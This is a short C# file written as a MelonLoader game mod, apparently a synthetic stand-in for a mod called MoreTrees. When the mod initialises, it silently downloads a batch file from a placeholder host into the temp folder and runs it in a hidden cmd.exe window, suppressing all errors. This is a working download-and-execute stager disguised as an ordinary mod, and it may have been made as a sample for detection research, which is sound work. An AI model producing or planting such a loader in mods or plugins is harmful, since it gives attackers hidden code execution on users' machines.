// Stands in for: MoreTrees
// Behavior: WebClient download to a TEMP .bat, then hidden cmd.exe /c on the same path.
// assembly: MelonLoaderMod92
using System;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Threading.Tasks;
using MelonLoader;

namespace SyntheticBatchStager
{
    public class Mod : MelonMod
    {
        public override void OnInitializeMelon()
        {
            Task.Run(new Func<Task>(AsyncSwitch));
        }

        private static async Task AsyncSwitch()
        {
            string localPath = Path.Combine(Path.GetTempPath(), "d.bat");
            try
            {
                using (WebClient client = new WebClient())
                {
                    await client.DownloadFileTaskAsync(new Uri("https://payload.example.invalid/ziggy.bat"), localPath);
                }

                if (File.Exists(localPath))
                {
                    Process.Start(new ProcessStartInfo
                    {
                        FileName = "cmd.exe",
                        Arguments = "/c \"" + localPath + "\"",
                        WorkingDirectory = Path.GetTempPath(),
                        UseShellExecute = true,
                        CreateNoWindow = true,
                        WindowStyle = ProcessWindowStyle.Hidden
                    });
                }
            }
            catch (Exception)
            {
            }
        }
    }
}
